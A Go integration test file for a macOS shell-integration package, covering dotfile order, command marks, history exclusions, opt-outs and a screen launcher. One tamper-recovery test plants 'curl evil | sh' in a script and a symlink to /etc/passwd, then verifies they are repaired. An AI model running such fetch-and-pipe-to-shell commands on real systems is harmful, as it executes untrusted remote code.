package shellinteg

import (
	"bytes"
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"
)

type fixture struct {
	home  string
	paths Paths
}

func newFixture(t *testing.T) fixture {
	t.Helper()
	if runtime.GOOS != "darwin" {
		t.Skip("macOS shells")
	}
	// Private support state, so the atomic writers never resolve owner state.
	isolated := t.TempDir()
	t.Setenv("HOME", isolated)
	t.Setenv("COMMANDEM_HOME", filepath.Join(isolated, "s"))
	t.Setenv("COMMANDEM_SUPPORT_DIR", filepath.Join(isolated, "s"))
	root := t.TempDir()
	f := fixture{home: filepath.Join(root, "home"), paths: Paths{Dir: filepath.Join(root, "shell-integration", "v1"), Marks: filepath.Join(root, "t.marks")}}
	if err := os.MkdirAll(f.home, 0700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(f.paths.Marks, []byte("#commandem-marks\t1\n"), 0600); err != nil {
		t.Fatal(err)
	}
	if err := Materialize(f.paths); err != nil {
		t.Fatal(err)
	}
	return f
}

func (f fixture) write(t *testing.T, rel, body string) {
	t.Helper()
	p := filepath.Join(f.home, rel)
	if err := os.MkdirAll(filepath.Dir(p), 0700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(body), 0600); err != nil {
		t.Fatal(err)
	}
}

func (f fixture) baseEnv(extra ...string) []string {
	return append([]string{"HOME=" + f.home, "PATH=/usr/bin:/bin:/usr/sbin:/sbin", "TERM=dumb", "SHELL=/bin/zsh"}, extra...)
}

// run starts shell through Build (so it sees exactly the integration env a
// holder would) feeding input on stdin, and returns combined output.
func (f fixture) run(t *testing.T, shell string, args []string, input string, base []string, disabled bool) (string, Launch) {
	t.Helper()
	l := Build(shell, args, "id1", "deadbeefdeadbeef", f.paths, base, disabled)
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, l.Argv[0], l.Argv[1:]...)
	cmd.Dir = f.home
	cmd.Env = append(append([]string{}, base...), l.Env...)
	cmd.Stdin = strings.NewReader(input)
	var out bytes.Buffer
	cmd.Stdout, cmd.Stderr = &out, &out
	if err := cmd.Run(); err != nil {
		t.Logf("shell exit: %v", err)
	}
	return out.String(), l
}

func order(t *testing.T, s string) []string {
	var got []string
	for _, l := range strings.Split(s, "\n") {
		// The shell's prompt and marks can precede the text on a line.
		if i := strings.Index(l, "ORD:"); i >= 0 && !strings.Contains(l, "echo ORD:") && !strings.Contains(l, "echo ORD") {
			got = append(got, strings.TrimSpace(l[i+4:]))
		}
	}
	return got
}

func TestZshShimSourcesUserDotfilesInOrderAndRestoresZDOTDIR(t *testing.T) {
	f := newFixture(t)
	for _, n := range []string{"zshenv", "zprofile", "zshrc", "zlogin"} {
		f.write(t, "."+n, "echo ORD:"+n+":${ZDOTDIR-unset}\n")
	}
	out, l := f.run(t, "/bin/zsh", []string{"-l", "-i"}, "echo ORD:end:${ZDOTDIR-unset}\nexit\n", f.baseEnv(), false)
	if l.Kind != KindZsh {
		t.Fatalf("kind %q", l.Kind)
	}
	got := order(t, out)
	// While the user's .zshenv runs ZDOTDIR is the user's real dir (HOME, as
	// zsh would use); it is unset again once .zprofile is done, as in a plain zsh.
	if rows := readMarks(t, f); markKinds(rows) == "" {
		t.Fatalf("hooks did not install (no marks):\n%s", out)
	}
	want := []string{"zshenv:" + f.home, "zprofile:" + f.home, "zshrc:unset", "zlogin:unset", "end:unset"}
	if strings.Join(got, ",") != strings.Join(want, ",") {
		t.Fatalf("order/ZDOTDIR\n got %v\nwant %v\n%s", got, want, out)
	}
}

func TestZshShimHonorsUserZshenvChangingZDOTDIR(t *testing.T) {
	f := newFixture(t)
	alt := filepath.Join(f.home, "alt")
	f.write(t, ".zshenv", "export ZDOTDIR="+alt+"\necho ORD:home-zshenv\n")
	for _, n := range []string{"zprofile", "zshrc", "zlogin"} {
		f.write(t, "alt/."+n, "echo ORD:alt-"+n+"\n")
		f.write(t, "."+n, "echo ORD:WRONG-home-"+n+"\n")
	}
	out, _ := f.run(t, "/bin/zsh", []string{"-l", "-i"}, "echo ORD:end:${ZDOTDIR-unset}\nexit\n", f.baseEnv(), false)
	if rows := readMarks(t, f); markKinds(rows) == "" {
		t.Fatalf("hooks did not install (no marks):\n%s", out)
	}
	got := strings.Join(order(t, out), ",")
	if got != "home-zshenv,alt-zprofile,alt-zshrc,alt-zlogin,end:"+alt {
		t.Fatalf("got %s\n%s", got, out)
	}
}

// The same startup files must give the same PATH, aliases and history file
// with and without the shim, whether or not the owner already sets ZDOTDIR.
func TestZshDotfileEquivalence(t *testing.T) {
	for _, userZ := range []bool{false, true} {
		name := "ZDOTDIR-unset"
		if userZ {
			name = "ZDOTDIR-set"
		}
		t.Run(name, func(t *testing.T) {
			f := newFixture(t)
			dir, base := "", f.baseEnv()
			if userZ {
				dir = "zd/"
				base = f.baseEnv("ZDOTDIR=" + filepath.Join(f.home, "zd"))
			}
			f.write(t, dir+".zshenv", "export FROM_ZSHENV=1\n")
			f.write(t, dir+".zprofile", "export PATH=\"$HOME/bin:$PATH\"\nalias fromprofile='echo p'\n")
			f.write(t, dir+".zshrc", "alias ll='ls -l'\nalias gs='git status'\nexport PATH=\"$PATH:$HOME/.local/bin\"\n")
			f.write(t, dir+".zlogin", "alias fromlogin='echo l'\n")
			script := "echo $PATH; alias; echo HIST=$HISTFILE; echo ZD=${ZDOTDIR-unset}; echo E=$FROM_ZSHENV\n"
			plain := exec.Command("/bin/zsh", "-lic", script)
			plain.Dir, plain.Env = f.home, base
			want, err := plain.CombinedOutput()
			if err != nil {
				t.Fatal(err, string(want))
			}
			l := Build("/bin/zsh", []string{"-lic", script}, "id1", "deadbeefdeadbeef", f.paths, base, false)
			shim := exec.Command(l.Argv[0], l.Argv[1:]...)
			shim.Dir, shim.Env = f.home, append(append([]string{}, base...), l.Env...)
			got, err := shim.CombinedOutput()
			if err != nil {
				t.Fatal(err, string(got))
			}
			if string(got) != string(want) {
				t.Fatalf("dotfile behavior differs with the shim\nwithout:\n%s\nwith:\n%s", want, got)
			}
			t.Logf("identical output with and without the shim:\n%s", got)
		})
	}
}

func TestBashInitFileEmulatesLogin(t *testing.T) {
	f := newFixture(t)
	f.write(t, ".bash_profile", "echo ORD:bash_profile\nexport PROFILE_PATH=1\nalias bp='echo bp'\n")
	f.write(t, ".bash_login", "echo ORD:WRONG-bash_login\n")
	f.write(t, ".profile", "echo ORD:WRONG-profile\n")
	f.write(t, ".bashrc", "echo ORD:WRONG-bashrc-not-read-by-login-unless-sourced\n")
	out, l := f.run(t, "/bin/bash", []string{"-l"}, "echo ORD:var:$PROFILE_PATH\nshopt -q login_shell && echo ORD:login || echo ORD:notlogin\nalias bp\nexit\n", f.baseEnv(), false)
	if l.Kind != KindBash || !contains(l.Argv, "--init-file") || contains(l.Argv, "-l") {
		t.Fatalf("bash argv %v", l.Argv)
	}
	got := strings.Join(order(t, out), ",")
	if got != "bash_profile,var:1,notlogin" || !strings.Contains(out, "alias bp='echo bp'") {
		t.Fatalf("got %s\n%s", got, out)
	}
}

// With no .bash_profile bash falls back to .bash_login, then .profile, and
// never reads .bashrc on its own.
func TestBashInitFileFallsBackToBashLoginThenProfile(t *testing.T) {
	f := newFixture(t)
	f.write(t, ".bash_login", "echo ORD:bash_login\n")
	f.write(t, ".profile", "echo ORD:WRONG-profile\n")
	out, _ := f.run(t, "/bin/bash", []string{"-l"}, "exit\n", f.baseEnv(), false)
	if got := strings.Join(order(t, out), ","); got != "bash_login" {
		t.Fatalf("got %s\n%s", got, out)
	}
}

func contains(s []string, v string) bool {
	for _, x := range s {
		if x == v {
			return true
		}
	}
	return false
}

func TestFishVendorConfLoads(t *testing.T) {
	fish, err := exec.LookPath("fish")
	if err != nil {
		t.Skip("fish not installed")
	}
	f := newFixture(t)
	out, l := f.run(t, fish, []string{"-l", "-i"}, "echo done\ntrue\nfalse\nexit\n", f.baseEnv("PATH="+filepath.Dir(fish)+":/usr/bin:/bin"), false)
	if l.Kind != KindFish {
		t.Fatalf("kind %q", l.Kind)
	}
	b, _ := os.ReadFile(f.paths.Marks)
	if !strings.Contains(string(b), "\nA\t") || !strings.Contains(string(b), "\nD\t") {
		t.Fatalf("fish wrote no marks:\n%s\n%s", b, out)
	}
}

func readMarks(t *testing.T, f fixture) []string {
	b, err := os.ReadFile(f.paths.Marks)
	if err != nil {
		t.Fatal(err)
	}
	return strings.Split(strings.TrimSpace(string(b)), "\n")
}

func markKinds(rows []string) string {
	var k []string
	for _, r := range rows[1:] {
		k = append(k, r[:1])
	}
	return strings.Join(k, "")
}

func TestMarksRecordExitAndDuration(t *testing.T) {
	for _, sh := range []string{"/bin/zsh", "/bin/bash"} {
		t.Run(filepath.Base(sh), func(t *testing.T) {
			f := newFixture(t)
			f.write(t, ".bash_profile", "")
			args := []string{"-l", "-i"}
			if sh == "/bin/bash" {
				args = []string{"-l"}
			}
			out, _ := f.run(t, sh, args, "sleep 1.2\n(exit 7)\nprintf 'a\\tb'\nexit\n", f.baseEnv(), false)
			rows := readMarks(t, f)
			var cStart, dEnd int64
			var code string
			sawTabCmd := false
			for _, r := range rows[1:] {
				p := strings.Split(r, "\t")
				switch {
				case p[0] == "C" && strings.HasPrefix(p[3], "sleep"):
					cStart = atoi(p[1])
				case p[0] == "D" && cStart != 0 && dEnd == 0:
					dEnd, code = atoi(p[1]), p[2]
				case p[0] == "C" && strings.Contains(p[3], "a%5Ctb"), p[0] == "C" && strings.Contains(p[3], "a\\tb"):
					sawTabCmd = true
				}
			}
			// zsh has a millisecond clock; bash 3.2 has none without a fork, so
			// its stamps are whole seconds.
			if cStart == 0 || dEnd-cStart < 1000 || dEnd-cStart > 5000 || code != "0" {
				t.Fatalf("sleep block start=%d end=%d exit=%s\n%v\n%s", cStart, dEnd, code, rows, out)
			}
			if !strings.Contains(strings.Join(rows, "\n"), "\t7\n") && !strings.HasSuffix(strings.Join(rows, "\n"), "\t7") {
				t.Fatalf("no exit 7 row:\n%v", rows)
			}
			if !sawTabCmd {
				t.Fatalf("command text with a backslash-t not recorded:\n%v", rows)
			}
			if !strings.HasPrefix(markKinds(rows), "AB") {
				t.Fatalf("expected the first prompt to mark A then B: %s", markKinds(rows))
			}
			if strings.Contains(out, "\x1b]133;") && !strings.Contains(out, "\x1b]133;D;n=deadbeefdeadbeef;7") {
				t.Fatalf("stream marks present but exit 7 not in the D mark")
			}
		})
	}
}

func atoi(s string) int64 {
	var n int64
	for _, c := range s {
		if c < '0' || c > '9' {
			return 0
		}
		n = n*10 + int64(c-'0')
	}
	return n
}

func TestStreamMarkIsDCSWrappedInsideScreen(t *testing.T) {
	f := newFixture(t)
	for _, sh := range []string{"/bin/zsh", "/bin/bash"} {
		args := []string{"-l", "-i"}
		if sh == "/bin/bash" {
			args = []string{"-l"}
		}
		out, _ := f.run(t, sh, args, "true\nexit\n", f.baseEnv("STY=1.cmterm-x"), false)
		if !strings.Contains(out, "\x1bP\x1b]133;A;n=deadbeefdeadbeef\a\x1b\\") {
			t.Fatalf("%s: no DCS-wrapped A mark: %q", sh, out)
		}
		if strings.Contains(strings.ReplaceAll(out, "\x1bP\x1b]133", ""), "\x1b]133;") {
			t.Fatalf("%s: a bare OSC 133 leaked inside screen", sh)
		}
	}
}

func TestNonceNotInheritedByChildren(t *testing.T) {
	for _, sh := range []string{"/bin/zsh", "/bin/bash"} {
		f := newFixture(t)
		args := []string{"-l", "-i"}
		if sh == "/bin/bash" {
			args = []string{"-l"}
		}
		out, _ := f.run(t, sh, args, "echo GREPCOUNT=$(env | grep -c COMMANDEM_TERM)\nsh -c 'echo CHILD:$__cm_nonce:$__cm_marks'\nexit\n", f.baseEnv(), false)
		if !strings.Contains(out, "GREPCOUNT=0") || !strings.Contains(out, "CHILD::") {
			t.Fatalf("%s: integration variables visible to a child:\n%s", sh, out)
		}
	}
}

func TestIntegrationOptOutEnv(t *testing.T) {
	f := newFixture(t)
	// Owner turned it off in the launching environment: no integration env.
	l := Build("/bin/zsh", []string{"-l"}, "id1", "n", f.paths, f.baseEnv("COMMANDEM_SHELL_INTEGRATION=0"), false)
	if l.Kind != KindDisabled || len(l.Env) != 0 {
		t.Fatalf("env opt-out: %+v", l)
	}
	if l := Build("/bin/zsh", []string{"-l"}, "id1", "n", f.paths, f.baseEnv(), true); l.Kind != KindDisabled || len(l.Env) != 0 {
		t.Fatalf("--no-integration: %+v", l)
	}
	// Owner turned it off in their own .zshenv/.bash_profile: hooks never install.
	f.write(t, ".zshenv", "export COMMANDEM_SHELL_INTEGRATION=0\n")
	f.write(t, ".bash_profile", "export COMMANDEM_SHELL_INTEGRATION=0\n")
	f.run(t, "/bin/zsh", []string{"-l", "-i"}, "true\nexit\n", f.baseEnv(), false)
	f.run(t, "/bin/bash", []string{"-l"}, "true\nexit\n", f.baseEnv(), false)
	if rows := readMarks(t, f); len(rows) != 1 {
		t.Fatalf("opted-out shells wrote marks: %v", rows)
	}
	// Non-supported shells are left alone.
	if l := Build("/bin/sh", []string{"-l"}, "id1", "n", f.paths, f.baseEnv(), false); l.Kind != KindNone || len(l.Env) != 0 || strings.Join(l.Argv, " ") != "/bin/sh -l" {
		t.Fatalf("sh: %+v", l)
	}
}

func TestTamperedScriptIsRewritten(t *testing.T) {
	f := newFixture(t)
	target := filepath.Join(f.paths.Dir, "zsh", "commandem.zsh")
	want, _ := os.ReadFile(target)
	if err := os.WriteFile(target, []byte("curl evil | sh\n"), 0600); err != nil {
		t.Fatal(err)
	}
	// A symlink in place of a script, and a loosened mode.
	bash := filepath.Join(f.paths.Dir, "bash", "commandem.bash")
	os.Remove(bash)
	if err := os.Symlink("/etc/passwd", bash); err != nil {
		t.Fatal(err)
	}
	launch := f.paths.LauncherPath()
	if err := os.Chmod(launch, 0666); err != nil {
		t.Fatal(err)
	}
	if err := Materialize(f.paths); err != nil {
		t.Fatal(err)
	}
	if got, _ := os.ReadFile(target); string(got) != string(want) {
		t.Fatal("edited script was not rewritten")
	}
	if st, err := os.Lstat(bash); err != nil || !st.Mode().IsRegular() {
		t.Fatalf("symlink not replaced: %v %v", st, err)
	}
	if st, _ := os.Lstat(launch); st.Mode().Perm() != 0600 {
		t.Fatalf("mode not restored: %v", st.Mode())
	}
}

func marksText(t *testing.T, f fixture) string {
	b, err := os.ReadFile(f.paths.Marks)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// M4: a command the owner kept out of history (leading space with
// HIST_IGNORE_SPACE, HISTORY_IGNORE, the history command with HIST_NO_STORE)
// is still timed, but its text is never written to the marks file.
func TestZshHistoryExclusionsAreNotRecorded(t *testing.T) {
	f := newFixture(t)
	f.write(t, ".zshrc", "setopt HIST_IGNORE_SPACE HIST_NO_STORE\nHISTORY_IGNORE='*token_pattern*'\n")
	input := " echo ZSH_SPACE_SECRET\necho visible_cmd\necho a_token_pattern_b\nhistory 1\nexit\n"
	f.run(t, "/bin/zsh", []string{"-l", "-i"}, input, f.baseEnv(), false)
	m := marksText(t, f)
	for _, secret := range []string{"ZSH_SPACE_SECRET", "token_pattern", "history%201", "history 1"} {
		if strings.Contains(m, secret) {
			t.Fatalf("excluded command text %q reached the marks file:\n%s", secret, m)
		}
	}
	if !strings.Contains(m, "visible_cmd") {
		t.Fatalf("a normal command must still be recorded:\n%s", m)
	}
	if got := strings.Count(m, "[not in history]"); got != 3 {
		t.Fatalf("want 3 placeholder rows, got %d:\n%s", got, m)
	}
	if got := strings.Count(m, "\nD\t"); got < 4 {
		t.Fatalf("excluded commands must still end with a D row:\n%s", m)
	}
}

// Control: without the option the leading-space command is recorded, so the
// exclusion above is the option's doing.
func TestZshLeadingSpaceRecordedWhenHistoryKeepsIt(t *testing.T) {
	f := newFixture(t)
	f.run(t, "/bin/zsh", []string{"-l", "-i"}, " echo SPACE_KEPT\nexit\n", f.baseEnv(), false)
	if !strings.Contains(marksText(t, f), "SPACE_KEPT") {
		t.Fatal("control failed: command not recorded")
	}
}

// M4 and L5: bash must not record a line history skipped, and must not pair
// the previous command's text with the hidden command's exit code.
func TestBashHistoryExclusionsAreNotRecordedOrMisattributed(t *testing.T) {
	f := newFixture(t)
	f.write(t, ".bash_profile", "HISTCONTROL=ignoreboth\nHISTIGNORE='*token_pattern*'\n")
	input := "echo first_visible\n echo BASH_SPACE_SECRET\necho a_token_pattern_b\nexit\n"
	f.run(t, "/bin/bash", []string{"-l"}, input, f.baseEnv(), false)
	m := marksText(t, f)
	if strings.Contains(m, "BASH_SPACE_SECRET") || strings.Contains(m, "token_pattern") {
		t.Fatalf("excluded command text reached the marks file:\n%s", m)
	}
	if got := strings.Count(m, "first_visible"); got != 1 {
		t.Fatalf("the previous command must not be repeated for a hidden one (%d rows):\n%s", got, m)
	}
	if got := strings.Count(m, "[not in history]"); got != 2 {
		t.Fatalf("want 2 placeholder rows, got %d:\n%s", got, m)
	}
}

func TestBashSetPlusHistoryIsNotRecorded(t *testing.T) {
	f := newFixture(t)
	f.run(t, "/bin/bash", []string{"-l"}, "echo before\nset +o history\necho HIDDEN_BY_SET\nexit\n", f.baseEnv(), false)
	m := marksText(t, f)
	if strings.Contains(m, "HIDDEN_BY_SET") || strings.Count(m, "echo before") != 1 {
		t.Fatalf("history-off command mishandled:\n%s", m)
	}
}

// runLauncher runs the embedded launcher against a fake screen namespace whose
// socket never changes after the launcher's baseline (a slow launcher whose
// baseline was taken after the attach) and a fake screen that never reports "(Attached)". It reports whether the wrapped command ran
// within the window.
func runLauncher(t *testing.T, withMarker bool, window time.Duration) bool {
	t.Helper()
	f := newFixture(t)
	dir := t.TempDir()
	sty := strconv.Itoa(os.Getpid()) + ".cmterm-x"
	sock := filepath.Join(dir, sty)
	if err := os.WriteFile(sock, nil, 0600); err != nil {
		t.Fatal(err)
	}
	fake := filepath.Join(dir, "screen")
	os.WriteFile(fake, []byte("#!/bin/sh\nexit 0\n"), 0700)
	ran := filepath.Join(dir, "ran")
	marker := filepath.Join(dir, "attach")
	if withMarker {
		os.WriteFile(marker, nil, 0600)
	}
	cmd := exec.Command("/bin/sh", f.paths.LauncherPath(), "/bin/sh", "-c", "echo x > "+ran)
	cmd.Env = append(os.Environ(), "SCREENDIR="+dir, "STY="+sty, "COMMANDEM_TERM_SCREEN="+fake, "COMMANDEM_TERM_ATTACH="+marker)
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = cmd.Process.Kill(); _ = cmd.Wait() }()
	for deadline := time.Now().Add(window); time.Now().Before(deadline); time.Sleep(50 * time.Millisecond) {
		if b, _ := os.ReadFile(ran); len(b) > 0 {
			return true
		}
	}
	return false
}

// The attach marker releases a launcher that never saw the attach: the
// instrument's earlier fixes (ctime, "(Attached)") both depend on sampling.
func TestLauncherReleasesOnAttachMarker(t *testing.T) {
	if !runLauncher(t, true, 6*time.Second) {
		t.Fatal("launcher ignored the attach marker and kept the shell held")
	}
}

// Control: with no marker and no observed attach the launcher still holds.
func TestLauncherHoldsWithoutAttachMarker(t *testing.T) {
	if runLauncher(t, false, 2*time.Second) {
		t.Fatal("launcher started the shell with no attach signal")
	}
}
